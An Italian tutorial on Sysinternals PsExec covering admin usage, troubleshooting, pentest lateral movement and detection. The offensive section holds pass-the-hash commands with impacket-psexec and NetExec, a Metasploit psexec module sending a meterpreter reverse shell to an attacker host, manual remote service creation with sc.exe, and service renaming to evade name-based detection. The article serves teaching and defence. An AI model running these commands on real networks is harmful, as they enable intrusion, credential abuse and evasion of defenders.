---
title: "PsExec: download, comandi, errori e uso nel pentest"
slug: psexec
description: "PsExec spiegato bene: download ufficiale, comandi remoti, PowerShell, SYSTEM e Access denied. Poi pass the hash con Impacket, tracce nei log e difese."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2026-02-21T00:00:00.000Z
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
lastmod: 2027-01-01T00:00:00.000Z
---
**PsExec è lo strumento Microsoft che esegue un comando su un altro computer Windows attraverso la rete.** Qui trovi il download ufficiale, i comandi pronti e la soluzione agli errori più comuni. Poi il lato offensivo: come si usa per il movimento laterale, anche da Kali e con il solo hash, che tracce lascia e come fermarlo.

## Che cos'è PsExec e a cosa serve

PsExec fa parte di **PsTools**, la raccolta gratuita di strumenti Sysinternals, che sono di Microsoft. Gli dai il nome di un computer e un comando: lui lo esegue là e ti riporta il risultato. Su quel computer non devi installare nulla prima.

Un amministratore lo usa per lanciare un controllo su tante macchine o riparare un PC lontano. Chi attacca lo usa per lo stesso motivo: con una password valida passa da un computer al successivo. MITRE lo cataloga come S0029 e lo collega a gruppi come Volt Typhoon, Turla e Akira.

## PsExec download e installazione

Scarica solo dalla [pagina ufficiale Microsoft](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Un `psexec.exe` preso altrove può essere stato manomesso. Da PowerShell:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Controlla la firma di Microsoft
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

Non c'è un programma di installazione: copialo in una cartella del `PATH` e lancialo. Nell'archivio trovi `PsExec.exe` e `PsExec64.exe`, quello per i sistemi a 64 bit. La prima volta accetta la licenza, altrimenti uno script resta fermo ad aspettare la finestra:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Funziona da Windows 8.1 e da Windows Server 2012 in su. Se l'antivirus lo segnala come «remote admin» non vuol dire che è infetto: Microsoft spiega che gli strumenti sono puliti, ma sono stati usati da virus.

## Come funziona PsExec

PsExec usa pezzi che Windows ha già: la condivisione dei file (**SMB**, porta 445) e i servizi, cioè i programmi che girano in sottofondo.

![Che cosa fa PsExec quando lanci un comando](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtJbCB0dW8gUEMgfCBDb21wdXRlciByZW1vdG8mcXVvdDssICZxdW90OyEgMSAmZ3Q7IDIgfCBFbnRyYSBuZWxsYSBjb25kaXZpc2lvbmUgYW1taW5pc3RyYXRpdmEmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29waWEgaWwgZmlsZSBQU0VYRVNWQy5leGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ3JlYSBlIGF2dmlhIGlsIHNlcnZpemlvIFBTRVhFU1ZDJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFJpbWFuZGEgaWwgcmlzdWx0YXRvIGRlbCBjb21hbmRvJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxNiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE0NS44OTIiIHk9Ijg5IiB3aWR0aD0iMjY4LjIxNyIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gRW50cmEgbmVsbGEgY29uZGl2aXNpb25lPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMTM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5hbW1pbmlzdHJhdGl2YTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTYxIiB4Mj0iNDEwIiB5Mj0iMTYxIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIxMjcuNzg3IiB5PSIxODUiIHdpZHRoPSIzMDQuNDI2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjA3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBDb3BpYSBpbCBmaWxlIFBTRVhFU1ZDLmV4ZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjM0IiB4Mj0iNDEwIiB5Mj0iMjM0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI5MC4wMzc2IiB5PSIyNTgiIHdpZHRoPSIzNzkuOTI1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBDcmVhIGUgYXZ2aWEgaWwgc2Vydml6aW8gUFNFWEVTVkM8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjMwNyIgeDI9IjQxMCIgeTI9IjMwNyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTA2Ljk4NiIgeT0iMzMxIiB3aWR0aD0iMzQ2LjAyNyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjM1MyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gUmltYW5kYSBpbCByaXN1bHRhdG8gZGVsIGNvbWFuZG88L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjM4MCIgeDI9IjE1MCIgeTI9IjM4MCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPklsIHR1byBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkNvbXB1dGVyIHJlbW90bzwvdGV4dD4KPC9zdmc+Cg==)

Il risultato torna attraverso una **named pipe**, un canale con un nome che due programmi usano per parlarsi. Alla fine il servizio viene tolto. Non c'è un interruttore per abilitare PsExec: sul computer remoto devono esserci tre cose.

- **La porta 445 aperta** verso il computer remoto.
- **Un account amministratore** su quel computer. Essere Domain Admin non serve.
- **La condivisione `ADMIN$`** raggiungibile e scrivibile: è la cartella `C:\Windows` vista dalla rete, che Windows crea da solo.

Per controllarle tutte insieme prova a collegarti alla condivisione. L'asterisco fa comparire la richiesta della password, che così non resta scritta:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

I dettagli del protocollo sono nella guida a [SMB e alla porta 445](/articoli/smb/).

## Comandi PsExec: sintassi ed esempi

Prima il computer, poi le opzioni, alla fine il comando da eseguire:

```cmd
psexec \\computer [opzioni] comando [argomenti]
```

| Opzione | Che cosa fa |
| --- | --- |
| `-u` e `-p` | Utente e password. Senza `-p` la password viene chiesta e non si vede |
| `-s` | Esegue come SYSTEM, l'account più potente della macchina |
| `-h` | Usa i diritti di amministratore completi, se l'account li ha |
| `-i` | Mostra il programma sul desktop della sessione indicata |
| `-c` | Copia prima il tuo programma sul computer remoto |
| `-d` | Non aspetta che il programma finisca |
| `-l` | Esegue con i diritti di un utente limitato |
| `-w` | Cartella di lavoro sul computer remoto |
| `-n` | Secondi di attesa per la connessione |
| `-r` | Cambia il nome del servizio |
| `-accepteula`, `-nobanner` | Niente finestra della licenza, niente intestazione |

Evita `-p` quando puoi. In rete la password viaggia cifrata, ma sul tuo PC resta nella riga di comando, che i registri di Windows possono salvare.

### Aprire un prompt dei comandi remoto

È l'uso più comune: una finestra `cmd` che lavora sull'altro computer.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Scrivi `hostname` per essere sicuro di dove ti trovi, ed `exit` per uscire. Se ti basta un comando, mettilo in fondo:

```cmd
:: Configurazione di rete
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Chi è collegato
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Con una pipe serve cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Senza `-u` il comando gira con il tuo account, ma da lì non raggiunge altre risorse di rete. Se deve leggere una cartella condivisa, indica l'utente con `-u`.

### PsExec come SYSTEM o come amministratore

Con `-s` il comando gira come **SYSTEM**. Serve per quello che nemmeno un amministratore può toccare, per esempio le chiavi di registro SAM e SECURITY. Funziona anche sul tuo PC, se non indichi un computer:

```cmd
:: Prompt come SYSTEM sul computer remoto
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registro di sistema come SYSTEM sul tuo PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Per i diritti completi del tuo account, senza diventare SYSTEM, usa `-h`. Per il secondo esempio apri il prompt con «Esegui come amministratore».

### PsExec con PowerShell

PowerShell è un programma come gli altri: lo metti al posto di `cmd.exe`. Per uno script, copialo prima sul computer remoto e indica il percorso intero, perché `-c` copia solo programmi eseguibili:

```cmd
:: Un comando solo
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Uno script
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Lanciare programmi, batch e MSI

```cmd
:: Copia un programma dal tuo PC e lo esegue
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Un file batch che si trova già là
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Un pacchetto MSI, senza finestre e senza riavvio
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

I percorsi dopo il comando sono sempre quelli del computer remoto.

### Più computer insieme

Scrivi un nome per riga in un file di testo e passalo con la chiocciola:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Con `\\*` il comando parte su tutti i computer del dominio. Provalo prima su uno solo: un errore lì diventa un errore ovunque.

### Attivare servizi e riavviare un PC a distanza

Sono i lavori per cui un amministratore apre PsExec più spesso, di solito quando gli altri accessi sono ancora spenti:

```cmd
:: Abilita PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Abilita il Desktop remoto
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Aggiorna i criteri di gruppo
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Riavvia fra un minuto: qui PsExec non serve
shutdown /r /m \\192.168.10.50 /t 60
```

Per il Desktop remoto deve essere aperta anche la sua regola nel firewall. Chi attacca usa gli stessi comandi per aprirsi una seconda strada: se li trovi nei log, chiedi chi li ha lanciati.

## PsExec: Access is denied e altri errori

**Access is denied** (accesso negato) ha tre cause frequenti:

1. **L'account non è amministratore** su quel computer. Lo verifichi con `net use`, come sopra.
2. **È un account locale e Windows gli toglie i diritti dalla rete.** È una protezione di UAC: vale per gli account locali, non per quelli di dominio. La soluzione pulita è un account di dominio che sia amministratore di quel PC.
3. **L'antivirus blocca** la copia del file o la creazione del servizio. Guarda i suoi avvisi sul computer remoto.

Per sapere se la protezione di UAC è attiva, sul computer remoto:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Se il valore non esiste o è 0, la protezione c'è. Con 1 è spenta: va bene in laboratorio, non in azienda, perché riapre la strada agli account locali rubati.

| Messaggio | Che cosa controllare |
| --- | --- |
| PsExec non è riconosciuto come comando | Il prompt non trova il file: entra nella cartella in cui lo hai estratto, oppure copialo in `C:\Windows\System32` |
| `The network path was not found` | Computer spento, nome sbagliato o porta 445 chiusa. Prova con l'indirizzo IP |
| `Couldn't install PSEXESVC service` | Permessi, antivirus o condivisione `ADMIN$` disattivata |
| `The specified service already exists` | È rimasto il servizio di prima: toglilo con `sc delete PSEXESVC` |
| `The handle is invalid` | Riprova con `-h` o con `-i` |

## PsExec nel pentest: movimento laterale

Il [movimento laterale](/articoli/lateral-movement/) è passare da un computer violato agli altri. Con una password o un hash da amministratore, PsExec ti dà una shell SYSTEM in pochi secondi. I comandi che seguono sono per laboratori, CTF e test autorizzati per iscritto.

Le credenziali arrivano di solito da un [dump delle credenziali](/articoli/credential-dumping/), dal [Kerberoasting](/articoli/kerberoasting/) o da una password riusata. Prima di lanciarlo ovunque, chiedi a [BloodHound](/articoli/bloodhound/) quale macchina ti avvicina all'obiettivo: ogni tentativo lascia tracce.

### impacket-psexec da Kali

Da Linux si usa `psexec.py` di [Impacket](/articoli/impacket/), che su Kali si chiama `impacket-psexec`. Fa la stessa cosa con un servizio diverso, e al posto della password accetta anche l'hash o un ticket:

```bash
# La password viene chiesta
impacket-psexec CORP/administrator@192.168.10.50

# Con l'hash NT (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Con un ticket Kerberos già in tuo possesso
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Un comando solo, senza aprire la shell
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

Il [pass the hash](/articoli/pass-the-hash/) funziona perché Windows, con l'autenticazione NTLM, usa l'hash e non la password. Con [Kerberos](/articoli/kerberos/) usa il nome del computer, mai l'IP. Dalla shell, `lget` scarica un file e `lput` lo carica. Se le lettere accentate escono sbagliate, aggiungi `-codec ibm850`.

### Trovare dove le credenziali funzionano

[NetExec](/articoli/netexec/) prova un account su tutta la rete. Dove compare `Pwn3d!` sei amministratore, quindi PsExec funzionerà:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Esegue un comando
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Conosci prima la regola di blocco degli account. Un hash sbagliato provato più volte può bloccare un utente vero.

### PsExec con Metasploit

Il modulo di [Metasploit](/articoli/metasploit/) fa lo stesso lavoro e ti lascia una sessione Meterpreter. In `SMBPass` puoi mettere la password o la coppia di hash:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Carica un programma sul bersaglio, quindi un antivirus lo ferma più facilmente.

### Fare la stessa cosa senza PsExec

PsExec automatizza una cosa che Windows sa già fare con `sc.exe`. Se non puoi portare strumenti, crea tu il servizio:

```cmd
:: Crea il servizio, lo avvia e legge il risultato
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Pulisce
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

L'avvio finisce con un errore di tempo scaduto, perché `cmd.exe` non è un vero servizio. Il comando però è già stato eseguito. Se invece la macchina esce su Internet, PsExec si può lanciare senza scaricarlo:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Cambiare nome al servizio: che cosa resta visibile

In un test concordato puoi verificare se chi difende cerca solo il nome `PSEXESVC`:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

Il nome cambia, il resto no. Windows registra comunque un servizio nuovo. Nel codice di Impacket 0.13.1 restano uguali anche i nomi delle pipe: quella principale si chiama `RemCom_communicaton`, con un errore di battitura che nessun programma normale ha.

## Alternative a PsExec

| Strumento | Porta | Copia un file | Crea un servizio | Quando sceglierlo |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Sì | Sì | Sei su Windows e ti serve SYSTEM subito |
| impacket-psexec | 445 | Sì | Sì | Sei su Linux, o hai solo l'hash |
| [smbexec](/articoli/smbexec/) | 445 | No | Sì, a ogni comando | Il programma caricato viene bloccato |
| [wmiexec](/articoli/wmiexec/) | 135 e 445 | No | No | Vuoi evitare il servizio |
| [dcomexec](/articoli/dcomexec/) | 135 e 445 | No | No | WMI è bloccato |
| [Evil-WinRM](/articoli/evilwinrm/) | 5985 | No | No | WinRM è attivo e vuoi PowerShell |

Per amministrare ogni giorno i tuoi computer la scelta migliore è PowerShell Remoting: niente file copiati e niente servizi creati. PsExec resta comodo quando WinRM è spento o ti serve SYSTEM.

## PSEXESVC.exe: riconoscere PsExec nei log

`PSEXESVC.exe` è la parte di PsExec che gira sul computer remoto, in `C:\Windows`. Se la trovi e nessun amministratore usa PsExec, trattala come un'intrusione finché non hai una spiegazione.

| Evento | Registro | Che cosa ti dice |
| --- | --- | --- |
| 7045 | System | È stato installato un servizio: nome, file e account |
| 4697 | Security | La stessa cosa, se il controllo «Security System Extension» è acceso |
| 4624 tipo 3 | Security | Accesso dalla rete: chi e da dove |
| 4672 | Security | L'accesso aveva diritti da amministratore |
| 5145 | Security | File aperto o scritto in `ADMIN$` |
| Sysmon 11 | Sysmon | File creato in `C:\Windows` |
| Sysmon 17 e 18 | Sysmon | Pipe creata o usata |

Parti dal 7045, che non richiede configurazione. Cerca tutti i servizi nuovi, non solo quelli con il nome famoso:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Poi unisci i segnali: un accesso di tipo 3, un file nuovo in `C:\Windows` e un servizio nuovo nello stesso minuto sono PsExec o un suo simile, con qualsiasi nome. Che cosa vuol dire tipo 3 è nella guida ai [tipi di logon](/articoli/logon-type-windows/).

### Le tracce che sfuggono spesso

Abbiamo aperto il programma ufficiale per vedere che cosa scrive, senza eseguirlo. Oltre al servizio usa un file di chiave:

- **`PSEXEC-<HOST>-<8 cifre>.key`** in `C:\Windows`. Il nome segue sempre questo schema, quindi è un buon indizio anche se il servizio ha un altro nome.
- **`\pipe\PSEXESVC`**, la pipe di PsExec. Per Impacket cerca `RemCom_`.
- **`EulaAccepted`** nel registro del computer da cui è partito l'attacco: dice che lì qualcuno ha usato PsExec.

```powershell
# Sul computer colpito
Get-ChildItem C:\Windows\PSEXEC-*.key

# Sul computer di partenza, con l'utente sospetto
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Togliere un servizio rimasto

Se la connessione cade, il servizio può restare. Se sospetti un attacco, prima salva file e log, poi:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Come difendersi da PsExec

PsExec non sfrutta una falla: usa credenziali valide. Togliere il programma serve a poco, conta rendere inutili le password rubate. In ordine di importanza:

1. **Password diverse per ogni amministratore locale**, con [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), che le cambia da solo. Così un hash rubato vale per un PC solo.
2. **Porta 445 chiusa tra i PC degli utenti.** Quasi mai due postazioni devono parlarsi, e il firewall di Windows basta.
3. **`LocalAccountTokenFilterPolicy` a 0** o assente, come nasce Windows.
4. **La regola di Defender** che blocca i processi creati da PsExec e WMI. Accendila prima in sola registrazione.
5. **Amministratori del dominio solo sui server che ne hanno bisogno**, mai sui PC comuni.

La regola di Defender si accende così, da PowerShell come amministratore:

```powershell
# Prima solo registrazione, per vedere che cosa bloccherebbe
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Quando non vedi più usi legittimi, passa da `AuditMode` a `Enabled`. Non usarla se gestisci i PC con Microsoft Configuration Manager: il suo client dipende da WMI.

## Domande frequenti su PsExec

### PsExec è un virus o è sicuro?

È uno strumento Microsoft firmato, quindi è sicuro se lo scarichi dal sito ufficiale. Gli antivirus lo segnalano perché molti attaccanti lo usano.

### Come uso PsExec con un altro utente?

Con `-u DOMINIO\utente`. La password ti viene chiesta. Per i diritti completi di amministratore aggiungi `-h`.

### PsExec funziona con l'hash al posto della password?

Quello di Sysinternals non ha un'opzione per l'hash. `impacket-psexec` sì, con `-hashes`.

### PsExec è incluso in Windows 11?

No, va scaricato a parte. Poi si usa come nelle versioni precedenti.

### PsExec lascia tracce?

Sì: almeno l'evento 7045 e l'accesso dalla rete. Cambiare nome al servizio non li toglie.

## Fonti

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
